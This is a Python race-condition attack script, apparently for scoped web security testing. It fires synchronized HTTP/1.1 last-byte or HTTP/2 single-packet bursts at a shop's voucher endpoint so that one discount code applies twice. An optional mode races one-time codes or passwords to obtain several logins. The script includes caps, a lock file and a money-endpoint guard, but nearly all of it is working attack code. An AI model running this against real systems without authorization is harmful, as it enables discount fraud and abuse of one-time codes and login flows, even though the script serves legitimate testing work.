import fcntl, glob, hashlib, http.cookiejar, json, os, re, socket, ssl, sys, time

HOST, PORT, TLS = "shop.example.com", 443, True    # from the scope block or a captured in-scope request
VERIFY   = True                                    # False only for a test host with a self-signed certificate
TOGETHER = False                                   # False: the sequence test. True: the burst
READ     = "/basket/summary"                       # the page that shows the state; read before and after
FIND     = r"(?i)SAVE-10|total.{0,15}"             # what carries the state; one word must already be on the page READ
GIVES    = ""                                      # section B only: a page to open with the login each answer gave
LOG      = "/tmp/rc-RUN-voucher.log"               # one name per hypothesis: it counts what you sent
MOST, ALL = 2, 6                                   # at once, in all. Raise them only as "Burst" in the settings allows
BACK     = True                                    # False only for what cannot be put back: a quota unit, a sent form, VALUE RACES

def who(n):                                        # login n, from its cookie jar
    jar = http.cookiejar.MozillaCookieJar(f"/tmp/rc-RUN-{n}.jar")
    jar.load(ignore_discard=True, ignore_expires=True)
    return {"user-agent": "Mozilla/5.0", "content-type": "application/json",
            "cookie": "; ".join(f"{c.name}={c.value}" for c in jar)}

REQS = [("POST", "/basket/voucher", who(1), b'{"voucher":"SAVE-10"}'),
        ("POST", "/basket/voucher", who(2), b'{"voucher":"SAVE-10"}')]

AUTH = HOST if PORT == (443 if TLS else 80) else f"{HOST}:{PORT}"
TOP, SUM, VALUE = 10, 26, True                     # written by the project settings: MOST, ALL and REQS do not lift them

def dial(alpn):
    s = socket.create_connection((HOST, PORT), 10)
    s.setsockopt(socket.IPPROTO_TCP, socket.TCP_NODELAY, 1)
    if not TLS: return s
    ctx = ssl.create_default_context(); ctx.set_alpn_protocols(alpn)
    if not VERIFY: ctx.check_hostname = False; ctx.verify_mode = ssl.CERT_NONE
    return ctx.wrap_socket(s, server_hostname=HOST)

def heads(m, h, b):
    return [(k.lower(), v) for k, v in h.items() if b or k.lower() != "content-type"] + \
           ([("content-length", str(len(b)))] if b or m != "GET" else [])

def read(s, end):
    s.settimeout(max(0.1, end - time.time()))
    try: return s.recv(65535)
    except OSError: return b""

def fire1(reqs):                                   # HTTP/1.1: one connection each, the last byte is held back
    socks, out = [], []
    for m, p, h, b in reqs:
        top = f"{m} {p} HTTP/1.1\r\nhost: {AUTH}\r\nconnection: close\r\n" + "".join(f"{k}: {v}\r\n" for k, v in heads(m, h, b))
        raw = top.encode() + b"\r\n" + b
        socks.append((dial(["http/1.1"]), raw[-1:])); socks[-1][0].sendall(raw[:-1])
    time.sleep(0.1)
    for s, last in socks: s.sendall(last)
    end = time.time() + 15
    for s, _ in socks:
        d = b""
        while x := read(s, end): d += x
        top, _, text = d.partition(b"\r\n\r\n")
        out.append((top.split()[1].decode() if top else "no answer", text, "; ".join(re.findall(r"(?im)^set-cookie: *([^;\r\n]+)", top.decode("latin-1")))))
    return out

def line():                                        # a new connection; returns the function that sends on it
    s = dial(["h2", "http/1.1"])
    if not TLS or s.selected_alpn_protocol() != "h2": s.close(); return fire1
    import h2.connection, h2.config, h2.events as ev
    c = h2.connection.H2Connection(h2.config.H2Configuration(client_side=True, header_encoding="utf-8"))
    c.initiate_connection()
    def fire2(reqs):                               # HTTP/2: everything that was held back leaves in one packet
        def head(m, p, h, b): return [(":method", m), (":authority", AUTH), (":scheme", "https"), (":path", p)] + heads(m, h, b)
        first, ids = c.get_next_available_stream_id(), {}
        for i in sorted(range(len(reqs)), key=lambda i: not reqs[i][3]):
            ids[i] = first + 2 * len(ids); m, p, h, b = reqs[i]
            if b: c.send_headers(ids[i], head(m, p, h, b)); c.send_data(ids[i], b[:-1])
        s.sendall(c.data_to_send()); time.sleep(0.1)
        for i, (m, p, h, b) in enumerate(reqs):
            if b: c.send_data(ids[i], b[-1:], end_stream=True)
            else: c.send_headers(ids[i], head(m, p, h, b), end_stream=True)
        last = c.data_to_send(); s.sendall(last)
        if len(last) > 1300: print("over one packet: send fewer requests")
        got, left, end = {i: ["no answer", b"", ""] for i in ids.values()}, set(ids.values()), time.time() + 15
        while left and (data := read(s, end)):
            for e in c.receive_data(data):
                n = getattr(e, "stream_id", 0)
                if isinstance(e, ev.ResponseReceived): got[n][0], got[n][2] = dict(e.headers)[":status"], "; ".join(v.split(";")[0] for k, v in e.headers if k == "set-cookie")
                elif isinstance(e, ev.DataReceived): got[n][1] += e.data; c.acknowledge_received_data(e.flow_controlled_length, n)
                elif isinstance(e, (ev.StreamEnded, ev.StreamReset)): left.discard(n)
                elif isinstance(e, ev.ConnectionTerminated): left.clear()
            s.sendall(c.data_to_send())
        return [got[ids[i]] for i in range(len(reqs))]
    return fire2

def one(req, send):                                # every request outside the burst: alone, one per second
    time.sleep(1); return send([req])[0]

def show(name, answer, find=None):                 # long tokens are cut, in a path too: this output is stored
    name, text = (re.sub(r"[\w.-]{24,}", lambda t: "..." + t[0][-4:], s) for s in (name, answer[1].decode("latin-1")))
    seen = [m[0] for m in re.finditer(find, text)][:20] if find else []
    print(name, answer[0], repr(text[:200]), f"FIND {seen}" if find else "", flush=True); return seen

def stop(why): sys.exit("nothing sent: " + why)

lock = open("/tmp/rc-RUN.lock", "a")
try: fcntl.flock(lock, fcntl.LOCK_EX | fcntl.LOCK_NB)
except OSError: stop("another run of this script is still going")
logs, NOTE = glob.glob("/tmp/rc-RUN-*.log"), LOG + ".json"       # NOTE: what the sequence tests of this hypothesis showed
kept = json.load(open(NOTE)) if os.path.exists(NOTE) else {"before": None, "after": [], "once": [], "won": False}
sent = sum(map(int, open(LOG))) if LOG in logs else 0
once = [hashlib.sha256(r[1].encode() + r[3]).hexdigest() for r in REQS if GIVES or b"passw" in r[3].lower()]
MONEY = r"(?i)/(?:checkout|(?:order|booking|subscription)s?(?:/[\w-]+/\w+)?|pay(?:ments?)?|refunds?|withdraw(?:als?)?|transfers?|payouts?)/?(?:\?|$)"
if not 2 <= len(REQS) <= min(MOST, TOP): stop(f"{len(REQS)} requests, send at least 2, at most {min(MOST, TOP)}")
if len({*logs, LOG}) > 4: stop("4 hypotheses raced, name the rest as not tested")
if len(set(once)) > 1: stop("different codes or passwords at once are guessing")
if not VALUE and any(m != "GET" and re.search(MONEY, p) for m, p, _, _ in REQS): stop("a COMMIT request, and Value actions is OFF")
if GIVES and set(once) & set(kept["once"]): stop("an earlier run used this code up, put a new one into REQS")
if TOGETHER:
    if sent + len(REQS) > min(ALL, SUM): stop(f"{sent} of {min(ALL, SUM)} sent, the tries are used up: not shown")
    if kept["before"] is None: stop("the sequence test comes first, TOGETHER = False")
    if kept["won"]: stop("the last burst looked like a win. Stop here. It was none? Run the sequence test again")
    time.sleep(max([0] + [5 - time.time() + os.path.getmtime(f) for f in logs]))
state, fire = ("GET", READ, who(1), b""), line()
was = show("before", one(state, fire), FIND)
if not was: stop("FIND matches nothing on the page READ, correct them")
if TOGETHER:
    if BACK and was != kept["before"]: stop(f"put the object back first. The sequence test began with {kept['before']}")
    time.sleep(1)
    with open(LOG, "a") as f: f.write(f"{len(REQS)}\n")
kept["once"] += once
with open(NOTE, "w") as f: json.dump(kept, f)
got, names = fire(REQS) if TOGETHER else [one(r, fire) for r in REQS], set()
for r, a in zip(REQS, got): show(r[0] + " " + r[1].split("?")[0], a)
for a in got if GIVES else []:                     # the short name differs when the two logins differ
    t = re.search(rb'"(?:access_)?token" *: *"([^"]+)', a[1])
    k, v = ("authorization", "Bearer " + t[1].decode()) if t else ("cookie", a[2])
    name, page = hashlib.sha256(v.encode()).hexdigest()[:6], one(("GET", GIVES, {"user-agent": "Mozilla/5.0", k: v}, b""), line())
    show("login " + name if v else "no login", page); names |= {name} if v and page[0] == "200" else set()
now = show("after ", one(state, line()), FIND)
kept["won"] = TOGETHER and (len(names) > 1 if GIVES else BACK and now != was and now not in kept["after"])
if not TOGETHER: kept["after"], kept["before"] = (kept["after"] if kept["before"] == was else []) + [now], was
with open(NOTE, "w") as f: json.dump(kept, f)
print("LOOKS LIKE A WIN: no more bursts, read again after 60 seconds, then put back." if kept["won"] else
      "NOTHING WORKED: this run shows nothing, check login, code, token and REQS." if (not names if GIVES else BACK and now == was) else
      "A miss: the state is one that a sequence test left." if TOGETHER and (BACK or GIVES) else "",
      "burst" if TOGETHER else "sequence", "over", fire.__name__)
